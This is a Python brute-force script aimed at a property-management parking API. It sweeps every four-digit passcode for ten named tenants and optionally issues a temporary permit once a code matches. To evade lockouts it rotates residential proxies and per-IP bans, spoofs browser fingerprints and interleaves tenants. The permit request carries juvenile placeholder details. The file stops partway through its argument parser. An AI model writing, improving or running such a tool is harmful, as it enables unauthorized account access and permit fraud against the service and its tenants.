#!/usr/bin/env python3
"""Parking passcode checker for api.propertyboss.io (two-stage auth flow).

The API now validates passcodes in two stages:
  Stage 1  POST /v1/accounts/auth/tokens  {location, tenant, password, limit}
           -> 200 {token, expires} on a correct code; 401 "Invalid passcode"
              on a wrong one; 403 after ~10 wrong codes per (exit IP, tenant)
              ("locked for 24 hours").
  Stage 2  POST /v1/permits/temporary with the exchanged token issues the
           permit. The SPA sends the token in the `tenant` field; we try that
           first and fall back to other shapes if the issue step rejects it.

Features:
  - Classifies every response: MATCH / DENIED / LOCKED / RATE_LIMITED / ERROR
  - 24h lock is per (exit IP, tenant): the exit IP is banned for that tenant
    and the code is retried on another proxy (never marked as denied)
  - 5m account lock is per tenant: only that tenant pauses, the others keep
    running on the same workers
  - Dead proxies are culled on network errors (cooldown, then removal)
  - Proxy pool loaded from file; exit IPs read from the sibling .json when
    present so siblings behind one exit IP share the lock bookkeeping
  - Every request appended to attempts.jsonl with status, latency, headers, body
  - Checkpoint/resume: (target, code) pairs with a final verdict are skipped
  - One console line per request; full header/body dump once per response shape
  - Live progress with counts, rate, ETA; metrics every 10 finals or 30 s
  - Speed metrics: latency avg/p95, worker-time split (request vs tenant-lock
    vs pool vs pacing), in-flight worker gauge, retries, per-tenant lock pauses

Usage:
  .venv/bin/python sweep_launcher.py --proxy-file proxies_dataimpulse.txt --no-stage-2
                                     # detached run: survives the session that
                                     # started it ending (SSH/Rex disconnect)
  .venv/bin/python probe_runner.py --proxy-file proxies_free.txt   # normal run
  .venv/bin/python probe_runner.py --fresh                         # ignore checkpoint
  .venv/bin/python probe_runner.py --stop-on-match                 # halt on first MATCH
  .venv/bin/python probe_runner.py --no-proxy                      # direct connection
"""
import argparse
import json
import os
import re
import sys
import threading
import time
from collections import Counter, deque
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from urllib.parse import urlparse

import requests

import tunnel_fix  # noqa: F401 -- applies the urllib3 CONNECT-tunnel Host fix


# ================= Configuration Area =================
# Target tenants: tenant keys as registered in the location (see tenants_dump.json).
# Display names are for logs only. Add/remove targets here.
TARGETS = [
    {"name": "126 Waypoint",   "tenant": "126WAYPOINT"},
    {"name": "212 Waypoint",   "tenant": "212WAYPOINT"},
    {"name": "111 Waypoint",   "tenant": "111WAYPOINT"},
    {"name": "365 Transport",  "tenant": "365TRANSPORT"},
    {"name": "405 Transport",  "tenant": "405TRANSPORT"},
    {"name": "311 Lodestar",   "tenant": "311LODESTAR"},
    {"name": "289 Lodestar",   "tenant": "289LODESTAR"},
    {"name": "267 Lodestar",   "tenant": "267LODESTAR"},
    {"name": "53 Ballast Point",  "tenant": "53BALLASTPOINT"},
    {"name": "57 Ballast Point",  "tenant": "57BALLASTPOINT"},
    # {"name": "281 Lodestar", "tenant": "281LODESTAR"},
]

SITE_ID = "k564q1ekn15p9dyg0a57xrm178"
POLICY_ID = "vrx2zeq3515h56pkzg02kjy9kc"

EXCHANGE_URL = "https://api.propertyboss.io/v1/accounts/auth/tokens"
ISSUE_URL = "https://api.propertyboss.io/v1/permits/temporary"

# Runtime settings (overridable via CLI flags)
DEFAULTS = {
    "workers": 10,
    "interval": 0.0,        # global minimum seconds between request starts (0 = off)
    "start": 0,             # inclusive code range
    "end": 9999,            # inclusive
    "timeout": 12,
}
MAX_RETRIES = 5             # network / 5xx / 429 retries per code
LOCK_WAIT_ROUNDS = 30       # max lock-wait rounds per code before giving up
PROXY_COOLDOWN = 600        # seconds a proxy rests after a network error
PROXY_DISABLE_AFTER = 3     # network errors before a proxy URL is removed
LOCK_24H = 24 * 3600        # server-reported per-(IP, tenant) lock duration
ATTEMPTS_LOG = "attempts.jsonl"
FINAL_RESULTS = "final_results.json"

# ================= Shared state =================
GUARD = threading.RLock()           # reentrant: pick_proxy -> proxy_available nesting
TENANT_LOCK_UNTIL = {}              # tenant key -> monotonic deadline (per-tenant locks)
ACCOUNT_LOCK_FALLBACK = 300         # seconds when an account-lock message has no number
NEXT_SLOT = 0.0                     # monotonic; global pacing scheduler
STOP = threading.Event()            # set with --stop-on-match after a MATCH
STATS = Counter()                   # outcome counters
MATCHES = {}                        # target name -> code, for this run
PROXY_LIST = []                     # active proxy URLs
PROXY_EXIT_IP = {}                  # proxy URL -> exit IP (from .json when available)
PROXY_ERRORS = {}                   # proxy URL -> consecutive network error count
PROXY_COOL_DOWN = {}                # proxy URL -> monotonic deadline
EXIT_IP_BANS = {}                   # (exit IP, tenant) -> monotonic deadline (24h lock)
NEXT_PROXY = 0                      # round-robin index into PROXY_LIST
SEEN_SHAPES = set()                 # (stage, status, body-prefix) already dumped in full
ATTEMPT_COUNT = 0                   # total requests made this run
FINAL_COUNT = 0                     # codes with a final verdict this run
LAST_METRICS = 0.0                  # monotonic; 30s metrics beat
START_MONO = time.monotonic()       # run start
_local = threading.local()          # per-thread requests.Session

# Speed metrics: where worker time goes and how fast requests answer.
LATENCIES = deque(maxlen=1000)      # recent stage-1 latencies (ms) for avg/p95
T_REQ = 0.0                         # cumulative worker-seconds inside requests
T_LOCK = 0.0                        # cumulative worker-seconds waiting on tenant locks
T_SLOT = 0.0                        # cumulative worker-seconds waiting on pacing slots
T_POOL = 0.0                        # cumulative worker-seconds waiting on the proxy pool
INFLIGHT = 0                        # workers currently inside a stage-1 request
INFLIGHT_MAX = 0                    # high-water mark of INFLIGHT
WORKER_COUNT = 0                    # configured worker count (for the gauge)
LOCK_SECS = {}                      # tenant key -> cumulative pause seconds
LOCK_N = Counter()                  # tenant key -> server lock events seen
RETRY_COUNT = 0                     # non-final retries (network errors, rate limits)
PREV_METRIC = (0.0, 0)              # (monotonic, count) at the previous metrics beat


def note_wait(field, secs):
    """Record worker-seconds spent not-in-request: field is req/lock/slot/pool."""
    global T_REQ, T_LOCK, T_SLOT, T_POOL
    if secs <= 0:
        return
    with GUARD:
        if field == "req":
            T_REQ += secs
        elif field == "lock":
            T_LOCK += secs
        elif field == "slot":
            T_SLOT += secs
        elif field == "pool":
            T_POOL += secs


def now_str():
    return datetime.now().strftime("%H:%M:%S")


def get_session():
    """One Session per thread: requests.Session is not thread-safe."""
    session = getattr(_local, "session", None)
    if session is None:
        session = requests.Session()
        session.headers.update({
            "User-Agent": ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                           "AppleWebKit/537.36 (KHTML, like Gecko) "
                           "Chrome/126.0.0.0 Safari/537.36"),
            "Accept": "application/json, text/plain, */*",
            # Exact Chrome 126 strings: a Chrome UA that sends urllib3's
            # default "gzip, deflate" is a fingerprint mismatch. Requires
            # brotlicffi + the zstd package in the venv, or br/zstd bodies
            # arrive undecoded (r.json() then fails and MATCH misreads).
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-US,en;q=0.9",
            "Origin": "https://www.propertyboss.io",
            "Referer": "https://www.propertyboss.io/",
        })
        _local.session = session
    return session


def build_exchange_payload(target, code):
    """Stage-1 form, mirroring the SPA's exchange call."""
    return {
        "location": SITE_ID,
        "tenant": target["tenant"],
        "password": str(code),
        "limit": "permits",
        "context": POLICY_ID,
    }


def build_issue_payload(target, code, token, variant):
    """Stage-2 permit fields. Variants encode the unresolved token placement:
    A: tenant=<exchanged token>   (what the SPA bundle does)
    B: tenant=<key> & token=<exchanged token>
    C: tenant=<key> & token=<raw code>   (the old single-stage flow)
    """
    base = {
        "location": SITE_ID,
        "policy": POLICY_ID,
        "vehicle": "GAY876",
        "space": "GUEST/VISITOR",
        "duration": "PT24H",
        "notes": "BMW",
        "name": "Gay Park",
        "email": "iamgay@gmail.com",
        "tel": "9092849078",
    }
    if variant == "A":
        base["tenant"] = token
    elif variant == "B":
        base["tenant"] = target["tenant"]
        base["token"] = token
    else:
        base["tenant"] = target["tenant"]
        base["token"] = str(code)
    return base


def classify(status, body):
    """Map an HTTP response to an outcome class."""
    if status in (200, 201):
        return "MATCH"
    if status == 429:
        return "RATE_LIMITED"
    if "locked" in body.lower():
        return "LOCKED"
    if status in (401, 403):
        return "DENIED"
    return "UNEXPECTED"


def lock_kind(body):
    """'account' for the 5m per-tenant login lock, 'ip' for the 24h per-(IP,
    tenant) lock, 'policy' for any other 'locked' body, else None."""
    low = body.lower()
    if "locked" not in low:
        return None
    if "from this ip" in low:
        return "ip"
    if "account is locked" in low:
        return "account"
    return "policy"


_UNIT_SECONDS = {"second": 1, "minute": 60, "hour": 3600, "day": 86400}


def lock_seconds(body, headers, kind):
    """How long a lock lasts: from the message ('locked for N minutes'), else
    Retry-After, else the per-kind default."""
    match = re.search(r"locked for (\d+)\s*(second|minute|hour|day)", body.lower())
    if match:
        return int(match.group(1)) * _UNIT_SECONDS[match.group(2)]
    retry_after = headers.get("Retry-After")
    if retry_after:
        try:
            return max(int(float(retry_after)), 1)
        except ValueError:
            pass
    if kind == "ip":
        return LOCK_24H
    if kind == "account":
        return ACCOUNT_LOCK_FALLBACK
    return 60


def log_attempt(record):
    """Append one full request record to the attempts log (thread-safe)."""
    global ATTEMPT_COUNT
    with GUARD:
        ATTEMPT_COUNT += 1
        with open(ATTEMPTS_LOG, "a", encoding="utf-8") as fh:
            fh.write(json.dumps(record, ensure_ascii=False) + "\n")


def dump_shape_once(stage, status, body, headers, code, outcome, verbose):
    """Print the full response once per distinct (stage, status, body-prefix).
    With --verbose, print every response in full."""
    shape = (stage, status, body[:60])
    with GUARD:
        if shape in SEEN_SHAPES:
            if not verbose:
                return False
        else:
            SEEN_SHAPES.add(shape)
    print(f"[{now_str()}] Full {outcome} dump ({stage}) for code {code} (HTTP {status}):")
    for key, value in headers.items():
        print(f"    {key}: {value}")
    print(f"    body: {body[:500]}")
    return True


def wait_if_locked(tenant):
    """Sleep until this tenant's lock deadline (account lock or direct-run
    backoff) is over. Other tenants are unaffected."""
    started = time.monotonic()
    while not STOP.is_set():
        with GUARD:
            remaining = TENANT_LOCK_UNTIL.get(tenant, 0.0) - time.monotonic()
        if remaining <= 0:
            break
        time.sleep(min(remaining, 1.0))
    slept = time.monotonic() - started
    if slept > 0:
        note_wait("lock", slept)
        with GUARD:
            LOCK_SECS[tenant] = LOCK_SECS.get(tenant, 0.0) + slept


def wait_for_slot(interval):
    """Global pacing: reserve one start slot, sleep until it. Across all workers
    at most one request starts per `interval` seconds."""
    global NEXT_SLOT
    if interval <= 0:
        return
    started = time.monotonic()
    with GUARD:
        slot = max(time.monotonic(), NEXT_SLOT)
        NEXT_SLOT = slot + interval
    delay = slot - time.monotonic()
    if delay > 0:
        time.sleep(delay)
    note_wait("slot", time.monotonic() - started)


# Rotating gateways: one URL, new exit IP per TCP connection. They need
# Connection: close (fresh connection = fresh exit IP) and must never be
# removed after errors or banned as a unit on an IP lock.
GATEWAY_HOSTS = {"gw.dataimpulse.com"}


def is_gateway(proxy):
    if not proxy:
        return False
    host = urlparse(proxy if "//" in proxy else f"//{proxy}").hostname
    return host in GATEWAY_HOSTS


def exit_ip_of(proxy):
    if not proxy:
        return "direct"
    with GUARD:
        known = PROXY_EXIT_IP.get(proxy)
    if known:
        return known
    return urlparse(proxy if "//" in proxy else f"//{proxy}").hostname or proxy


def proxy_available(proxy, tenant):
    now = time.monotonic()
    if not proxy:
        return True
    with GUARD:
        if PROXY_COOL_DOWN.get(proxy, 0) > now:
            return False
        if EXIT_IP_BANS.get((exit_ip_of(proxy), tenant), 0) > now:
            return False
    return True


def pick_proxy(tenant):
    """Round-robin over proxies not locked/cooled-down for this tenant.
    Returns None when none is usable (caller waits via wait_for_pool)."""
    if not PROXY_LIST:
        return None
    global NEXT_PROXY
    with GUARD:
        n = len(PROXY_LIST)
        for _ in range(n):
            proxy = PROXY_LIST[NEXT_PROXY % n]
            NEXT_PROXY += 1
            if proxy_available(proxy, tenant):
                return proxy
    return None


def wait_for_pool(tenant):
    """Sleep until the earliest proxy cooldown / exit-IP ban for this tenant
    expires. Returns immediately when the pool is empty or unrestricted."""
    if not PROXY_LIST:
        return
    started = time.monotonic()
    while not STOP.is_set():
        with GUARD:
            now = time.monotonic()
            deadlines = [d for (ip, t), d in EXIT_IP_BANS.items()
                         if t == tenant and d > now]
            deadlines += [d for d in PROXY_COOL_DOWN.values() if d > now]
            if not deadlines:
                break
            remaining = min(deadlines) - now
        time.sleep(min(remaining, 5.0))
    note_wait("pool", time.monotonic() - started)


def handle_proxy_failure(proxy):
    """Cooldown a proxy after a network error; remove it after repeated ones.
    A rotating gateway is never removed and rests only briefly: the next
    attempt opens a fresh connection and gets a new exit IP anyway."""
    if not proxy:
        return
    rest = 30 if is_gateway(proxy) else PROXY_COOLDOWN
    with GUARD:
        PROXY_ERRORS[proxy] = PROXY_ERRORS.get(proxy, 0) + 1
        PROXY_COOL_DOWN[proxy] = time.monotonic() + rest
        if (not is_gateway(proxy)
                and PROXY_ERRORS[proxy] >= PROXY_DISABLE_AFTER
                and proxy in PROXY_LIST):
            print(f"[{now_str()}] Proxy {proxy} failed {PROXY_ERRORS[proxy]}x. "
                  f"Removing it. {len(PROXY_LIST) - 1} proxies left.")
            PROXY_LIST.remove(proxy)


def handle_proxy_success(proxy):
    if not proxy:
        return
    with GUARD:
        PROXY_ERRORS[proxy] = 0
        PROXY_COOL_DOWN.pop(proxy, None)


def ban_exit_ip(proxy, tenant, seconds=LOCK_24H):
    """Mark an exit IP as locked for one tenant (24h server lock)."""
    ip = exit_ip_of(proxy)
    with GUARD:
        EXIT_IP_BANS[(ip, tenant)] = time.monotonic() + seconds
    left = sum(1 for p in PROXY_LIST if proxy_available(p, tenant)) if PROXY_LIST else 0
    print(f"[{now_str()}] 24h lock: exit IP {ip} banned for {tenant}. "
          f"~{left} proxy URLs still usable for it.")


def exchange_code(target, code, proxy, args):
    """Stage 1: validate one code. Returns (verdict, token) where verdict is
    'match' / 'denied' / 'locked' / 'rate' / 'unexpected' / 'error'."""
    global INFLIGHT, INFLIGHT_MAX
    payload = build_exchange_payload(target, code)
    req_proxies = {"http": proxy, "https": proxy} if proxy else None
    req_headers = {"Connection": "close"} if is_gateway(proxy) else None
    started = time.monotonic()
    with GUARD:
        INFLIGHT += 1
        INFLIGHT_MAX = max(INFLIGHT_MAX, INFLIGHT)
    try:
        response = get_session().post(EXCHANGE_URL, data=payload,
                                      proxies=req_proxies, headers=req_headers,
                                      timeout=args.timeout)
    except requests.RequestException as exc:
        latency_ms = int((time.monotonic() - started) * 1000)
        # Timeouts count too: when errors spike, latency p95 must show it.
        note_wait("req", latency_ms / 1000.0)
        with GUARD:
            LATENCIES.append(latency_ms)
        return "error", None, str(exc), latency_ms
    finally:
        with GUARD:
            INFLIGHT -= 1
    latency_ms = int((time.monotonic() - started) * 1000)
    note_wait("req", latency_ms / 1000.0)
    with GUARD:
        LATENCIES.append(latency_ms)
    body_text = response.text or ""
    status = response.status_code

    outcome = classify(status, body_text)
    log_attempt({
        "ts": now_str(), "stage": "exchange", "target": target["name"], "code": code,
        "proxy": proxy, "exit_ip": exit_ip_of(proxy), "status": status,
        "outcome": outcome, "latency_ms": latency_ms,
        "headers": dict(response.headers), "body": body_text[:1000],
        "final": outcome in ("MATCH", "DENIED"),
    })
    dump_shape_once("exchange", status, body_text, response.headers,
                    code, outcome, args.verbose)

    if outcome == "MATCH":
        try:
            token = response.json().get("token")
        except (json.JSONDecodeError, ValueError):
            token = None
        if token:
            return "match", token, body_text[:120], latency_ms
        return "unexpected", None, "200 without token", latency_ms
    if outcome == "DENIED":
        return "denied", None, "Invalid passcode", latency_ms
    if outcome == "LOCKED":
        kind = lock_kind(body_text)
        secs = lock_seconds(body_text, response.headers, kind)
        return "locked", None, (kind, secs), latency_ms
    if outcome == "RATE_LIMITED":
        return "rate", None, body_text[:120], latency_ms
    return "unexpected", None, f"HTTP {status} {body_text[:120]}", latency_ms


def issue_permit(target, code, token, proxy, args):
    """Stage 2: issue the permit with the exchanged token. Tries payload
    variants and reports which one the API accepted. Returns a log dict."""
    results = []
    for variant in ("A", "B", "C"):
        payload = build_issue_payload(target, code, token, variant)
        req_proxies = {"http": proxy, "https": proxy} if proxy else None
        req_headers = {"Connection": "close"} if is_gateway(proxy) else None
        started = time.monotonic()
        try:
            response = get_session().post(ISSUE_URL, data=payload,
                                          proxies=req_proxies, headers=req_headers,
                                          timeout=args.timeout)
        except requests.RequestException as exc:
            results.append({"variant": variant, "error": str(exc)})
            continue
        latency_ms = int((time.monotonic() - started) * 1000)
        body_text = response.text or ""
        ok = response.status_code in (200, 201)
        results.append({"variant": variant, "status": response.status_code,
                        "ok": ok, "latency_ms": latency_ms, "body": body_text[:500]})
        log_attempt({
            "ts": now_str(), "stage": "issue", "target": target["name"], "code": code,
            "proxy": proxy, "variant": variant, "status": response.status_code,
            "outcome": "MATCH" if ok else classify(response.status_code, body_text),
            "latency_ms": latency_ms, "headers": dict(response.headers),
            "body": body_text[:1000], "final": True,
        })
        dump_shape_once("issue", response.status_code, body_text, response.headers,
                        code, "MATCH" if ok else "ISSUE-FAIL", args.verbose)
        if ok:
            return {"issued": True, "variant": variant, "attempts": results}
    return {"issued": False, "attempts": results}


def validate_code(target, code, args):
    """Try one code through both stages. Returns a final verdict dict, or None
    if the run was stopped."""
    global RETRY_COUNT
    net_retries = 0
    lock_rounds = 0

    while not STOP.is_set():
        wait_if_locked(target["tenant"])
        if STOP.is_set():
            return None
        wait_for_slot(args.interval)

        proxy = pick_proxy(target["tenant"])
        if proxy is None:
            wait_for_pool(target["tenant"])
            proxy = pick_proxy(target["tenant"])
        verdict, token, message, _latency = exchange_code(target, code, proxy, args)

        if verdict == "error":
            handle_proxy_failure(proxy)
            net_retries += 1
            with GUARD:
                RETRY_COUNT += 1
            log_attempt({
                "ts": now_str(), "stage": "exchange", "target": target["name"],
                "code": code, "proxy": proxy, "outcome": "ERROR", "error": message,
                # Never final: a network failure is not a verdict, so resume
                # re-checks the pair instead of silently skipping it.
                "final": False,
            })
            if net_retries > MAX_RETRIES:
                return {"target": target["name"], "code": code, "outcome": "ERROR",
                        "message": f"network: {message}"}
            time.sleep(1)
            continue

        if verdict == "denied":
            handle_proxy_success(proxy)
            return {"target": target["name"], "code": code, "outcome": "DENIED",
                    "status": 401, "message": "Invalid passcode"}

        if verdict == "locked":
            kind, secs = message  # lock_kind() + lock_seconds() results
            with GUARD:
                LOCK_N[target["tenant"]] += 1
            if kind == "ip":
                if is_gateway(proxy):
                    pass  # rotation hands out a fresh exit IP on the retry
                elif proxy is not None:
                    ban_exit_ip(proxy, target["tenant"], secs)
                else:
                    # Direct connection locked for this tenant: retry hourly
                    # rather than sleeping the full 24h.
                    with GUARD:
                        deadline = time.monotonic() + min(secs, 3600)
                        if deadline > TENANT_LOCK_UNTIL.get(target["tenant"], 0.0):
                            TENANT_LOCK_UNTIL[target["tenant"]] = deadline
            else:
                # Per-tenant lock (5m account lock): pause only this tenant.
                with GUARD:
                    deadline = time.monotonic() + secs
                    if deadline > TENANT_LOCK_UNTIL.get(target["tenant"], 0.0):
                        TENANT_LOCK_UNTIL[target["tenant"]] = deadline
                        print(f"[{now_str()}] {target['name']}: server locked this "
                              f"tenant for {secs // 60}m. Pausing this tenant only.")
            lock_rounds += 1
            if lock_rounds > LOCK_WAIT_ROUNDS:
                return {"target": target["name"], "code": code, "outcome": "ERROR",
                        "message": f"still locked after {lock_rounds} rounds"}
            continue

        if verdict == "rate":
            handle_proxy_success(proxy)
            net_retries += 1
            with GUARD:
                RETRY_COUNT += 1
            if net_retries > MAX_RETRIES:
                return {"target": target["name"], "code": code, "outcome": "ERROR",
                        "message": "rate limited, retries exhausted"}
            time.sleep(5 * net_retries)
            continue

        if verdict == "unexpected":
            handle_proxy_success(proxy)
            net_retries += 1
            with GUARD:
                RETRY_COUNT += 1
            if net_retries > MAX_RETRIES:
                return {"target": target["name"], "code": code, "outcome": "ERROR",
                        "message": f"unexpected: {message}"}
            time.sleep(1)
            continue

        # verdict == "match": stage 1 confirmed the code. Stage 2 (optional)
        # issues the permit; --no-stage-2 skips it so nothing gets booked.
        handle_proxy_success(proxy)
        if args.no_stage_2:
            print(f"[{now_str()}] MATCH {target['name']} code {code} "
                  f"(stage 1 confirmed, token={token[:16]}...)")
            return {"target": target["name"], "code": code, "outcome": "MATCH",
                    "status": 200, "token": token, "issue": {"skipped": True},
                    "message": "code valid (stage 1 only; permit not issued)"}
        issue = issue_permit(target, code, token, proxy, args)
        variant = issue.get("variant")
        if issue["issued"]:
            print(f"[{now_str()}] MATCH {target['name']} code {code} "
                  f"(issued via variant {variant}, token={token[:16]}...)")
        else:
            statuses = ",".join(str(a.get("status", "err")) for a in issue["attempts"])
            print(f"[{now_str()}] MATCH {target['name']} code {code} "
                  f"(exchange OK, issue failed: {statuses})")
        return {"target": target["name"], "code": code, "outcome": "MATCH",
                "status": 200, "token": token, "issue": issue,
                "message": ("permit issued" if issue["issued"]
                            else "code valid but permit issue failed")}

    return None


def load_checkpoint():
    """(target, code) pairs that already have a final verdict in the log."""
    done = set()
    matches = {}
    try:
        with open(ATTEMPTS_LOG, "r", encoding="utf-8") as fh:
            for line in fh:
                try:
                    rec = json.loads(line)
                except json.JSONDecodeError:
                    continue
                if rec.get("stage") != "exchange":
                    continue
                if rec.get("final"):
                    done.add((rec.get("target"), rec.get("code")))
                    if rec.get("outcome") == "MATCH":
                        matches[rec.get("target")] = rec.get("code")
    except FileNotFoundError:
        pass
    return done, matches


def maybe_metrics(count, total, tasks_left):
    global LAST_METRICS, PREV_METRIC
    now = time.monotonic()
    with GUARD:
        due = (count % 10 == 0 and count > 0) or (now - LAST_METRICS >= 30 and count > 0)
        if due:
            LAST_METRICS = now
    if not due:
        return
    elapsed = now - START_MONO
    rate = count / elapsed * 60 if elapsed > 0 else 0
    with GUARD:
        stats = dict(STATS)
        proxies_left = len(PROXY_LIST)
        lat = sorted(LATENCIES)
        inflight = INFLIGHT
        worker_count = WORKER_COUNT
        t_req, t_lock, t_slot, t_pool = T_REQ, T_LOCK, T_SLOT, T_POOL
        retries = RETRY_COUNT
        lock_secs = dict(LOCK_SECS)
        prev_t, prev_c = PREV_METRIC
        PREV_METRIC = (now, count)
    # Windowed rate since the previous beat: the cumulative average hides a
    # slow-down (or speed-up) that just happened; the window rate is what the
    # ETA should use.
    win = (count - prev_c) / (now - prev_t) * 60 if now > prev_t else 0.0
    eta_rate = win if win > 0 else rate
    eta_min = (tasks_left / eta_rate) if eta_rate > 0 else float("inf")
    lat_txt = "-"
    if lat:
        avg = sum(lat) / len(lat)
        p95 = lat[min(len(lat) - 1, int(len(lat) * 0.95))]
        lat_txt = f"{avg:.0f}/{p95}ms"
    accounted = t_req + t_lock + t_slot + t_pool
    split = "-"
    if accounted > 0:
        split = (f"req {t_req / accounted:.0%} lock {t_lock / accounted:.0%} "
                 f"pool {t_pool / accounted:.0%} slot {t_slot / accounted:.0%}")
    top = sorted(lock_secs.items(), key=lambda kv: -kv[1])[:2]
    lock_txt = ", ".join(f"{k} {v:.0f}s" for k, v in top if v >= 5) or "-"
    print(f"--- Progress: {count}/{total} | {stats} | {rate:.1f} c/min avg, "
          f"{win:.1f} c/min win | ETA {eta_min:.0f} min | lat {lat_txt} avg/p95 | "
          f"inflight {inflight}/{worker_count} | worker time: {split} | "
          f"retries {retries} | lock pauses: {lock_txt} | "
          f"proxies: {proxies_left} ---")


def run_probe_sweep(targets, codes, args):
    global FINAL_COUNT, START_MONO, LAST_METRICS, WORKER_COUNT

    done, matches = (set(), {})
    if not args.fresh:
        done, matches = load_checkpoint()
    MATCHES.update(matches)

    for t in targets:
        if t["name"] in matches:
            print(f"Checkpoint already contains a MATCH for {t['name']} "
                  f"(code {matches[t['name']]}).")

    # A tenant holds exactly one passcode, so once one is matched the rest of
    # its codes are guaranteed DENIEDs — drop it from the task list. This also
    # stops the match from keeping that tenant's 5-minute lock counter hot,
    # which would lock out manual probes against the matched tenant.
    targets = [t for t in targets if t["name"] not in matches]

    # Interleave round-robin across tenants (code-major), NOT target-major. If
    # all of one tenant's tasks were queued first, every worker would grab them
    # and a single tenant's 5m account lock would park the entire sweep. With
    # code-major order the workers spread over all tenants, so a lock only parks
    # that tenant's share while the others keep running.
    tasks = [(t, c) for c in codes for t in targets
             if (t["name"], c) not in done]
    skipped = len(targets) * len(codes) - len(tasks)
    if skipped:
        print(f"Resuming: skipping {skipped} (tenant, code) pairs with a final "
              f"verdict in {ATTEMPTS_LOG}. ({len(tasks)} left.) "
              f"Use --fresh to re-check.")

    print(f"Starting run: {len(targets)} target(s), {len(tasks)} (tenant, code) "
          f"pairs to check, "
          f"{args.workers} workers, {len(PROXY_LIST)} proxies, "
          f"stop-on-match: {'yes' if args.stop_on_match else 'no (scan all targets; stops once every target has matched)'}, "
          f"stage 2: {'off' if args.no_stage_2 else 'on'}")
    START_MONO = time.monotonic()
    LAST_METRICS = time.monotonic()
    WORKER_COUNT = args.workers

    with ThreadPoolExecutor(max_workers=args.workers) as executor:
        future_to_task = {executor.submit(validate_code, t, c, args): (t, c)
                          for t, c in tasks}
        for future in as_completed(future_to_task):
            if future.cancelled():
                continue
            try:
                result = future.result()
            except Exception as exc:  # collector must never die
                result = {"target": "?", "code": "?", "outcome": "ERROR",
                          "message": f"collector crash: {exc}"}
            if result is None:
                continue

            stop_now = False
            with GUARD:
                STATS[result["outcome"]] += 1
                FINAL_COUNT += 1
                count = FINAL_COUNT
                if result["outcome"] == "MATCH":
                    matched_name = result["target"]
                    MATCHES[matched_name] = result["code"]
                    # Mid-run pruning: a tenant holds exactly one passcode, so
                    # once its code is found every still-queued probe for it is
                    # a guaranteed DENIED. Cancel those futures now — the
                    # running-process twin of the startup filter above — and
                    # hand the workers back to the remaining targets. This
                    # also lets the matched tenant's 5-minute lock counter go
                    # cold. Cancelled futures are skipped by as_completed();
                    # their (tenant, code) pairs stay unrecorded, so a resume
                    # would re-check them only if the sweep restarts before
                    # every target has matched.
                    pruned = sum(1 for fut, (t, _c) in future_to_task.items()
                                 if t["name"] == matched_name and fut.cancel())
                    if pruned:
                        print(f"=== {matched_name} matched mid-run — pruned "
                              f"{pruned} queued probe(s) for it ===")
                    # Scan all targets, but stop as soon as every target has a
                    # code — scanning the remaining codes can no longer find
                    # anything new. (--stop-on-match keeps its first-match
                    # behavior and takes precedence.)
                    if not STOP.is_set() and (
                            args.stop_on_match
                            or all(t["name"] in MATCHES for t in targets)):
                        STOP.set()
                        if not args.stop_on_match:
                            print(f"=== ALL {len(targets)} TARGETS MATCHED — "
                                  f"stopping sweep ===")
                        executor.shutdown(wait=False, cancel_futures=True)
                        # Leave the loop now: as_completed() blocks forever on
                        # futures that shutdown() cancelled — they never reach
                        # a worker, so its waiter is never woken. In-flight
                        # requests still finish during executor cleanup.
                        stop_now = True

            if result["outcome"] != "MATCH":
                icon = {"DENIED": "x", "ERROR": "!", "UNEXPECTED": "?",
                        "LOCKED": "L", "RATE_LIMITED": "~"}[result["outcome"]]
                print(f"[{now_str()}] {icon} {result['code']} {result['outcome']} "
                      f"({result.get('status', '-')}) {result['message']} "
                      f"[{result['target']}]")

            maybe_metrics(count, len(tasks), len(tasks) - count)

            if stop_now:
                # Stop consuming now. as_completed() would otherwise block
                # forever on the futures shutdown() cancelled (a cancelled
                # future never reaches a worker, so its waiter is never
                # notified). In-flight requests still finish during the
                # executor cleanup below and log themselves to the checkpoint.
                break

    elapsed = time.monotonic() - START_MONO
    print(f"\nDone in {elapsed:.1f}s. Final stats: {dict(STATS)}")
    with GUARD:
        lat = sorted(LATENCIES)
        summary = {
            "finished_at": datetime.now().isoformat(timespec="seconds"),
            "elapsed_seconds": round(elapsed, 1),
            "stats": dict(STATS),
            "attempts_logged": ATTEMPT_COUNT,
            "matches": dict(MATCHES),
            "speed": {
                "worker_seconds": {
                    "request": round(T_REQ, 1),
                    "tenant_lock_wait": round(T_LOCK, 1),
                    "pool_wait": round(T_POOL, 1),
                    "pacing_wait": round(T_SLOT, 1),
                },
                "latency_ms": {
                    "avg": round(sum(lat) / len(lat)) if lat else None,
                    "p95": lat[min(len(lat) - 1, int(len(lat) * 0.95))] if lat else None,
                    "samples": len(lat),
                },
                "retries": RETRY_COUNT,
                "lock_events": dict(LOCK_N),
                "lock_pause_seconds": {k: round(v, 1) for k, v in LOCK_SECS.items()},
            },
        }
    with open(FINAL_RESULTS, "w", encoding="utf-8") as fh:
        json.dump(summary, fh, indent=2)
    print(f"Summary written to {FINAL_RESULTS}. Full request log: {ATTEMPTS_LOG}.")


def load_proxy_file(path):
    """Load proxies from a text file; read exit IPs from a sibling .json when
    present (325 URLs may share 77 exit IPs, and the lock is per exit IP)."""
    with open(path, encoding="utf-8") as fh:
        for line in fh:
            line = line.strip()
            if line and not line.startswith("#"):
                PROXY_LIST.append(line)
    json_path = os.path.splitext(path)[0] + ".json"
    if os.path.exists(json_path):
        try:
            with open(json_path, encoding="utf-8") as fh:
                data = json.load(fh)
            for item in data if isinstance(data, list) else data.get("proxies", []):
                addr = item.get("addr")
                ip = item.get("exit_ip")
                if addr and ip:
                    url = addr if "//" in addr else f"http://{addr}"
                    PROXY_EXIT_IP[url] = ip
            distinct = len(set(PROXY_EXIT_IP.values()))
            print(f"Loaded exit-IP map for {len(PROXY_EXIT_IP)} proxies "
                  f"({distinct} distinct exit IPs) from {json_path}")
        except (json.JSONDecodeError, OSError) as exc:
            print(f"Warning: could not read {json_path}: {exc}")


def parse_args():
    parser = argparse.ArgumentParser(
        description="Internal parking passcode sweep (propertyboss.io, two-stage auth)")
    parser.add_argument("--workers", type=int, default=DEFAULTS["workers"])
    parser.add_argument("--interval", type=float, default=DEFAULTS["interval"],
                        help="global minimum seconds between request starts")
    parser.add_argument("--start", type=int, default=DEFAULTS["start"],
                        help="first code (inclusive)")
    parser.add_argument("--end", type=int, default=DEFAULTS["end"],
                        help="last code (inclusive)")
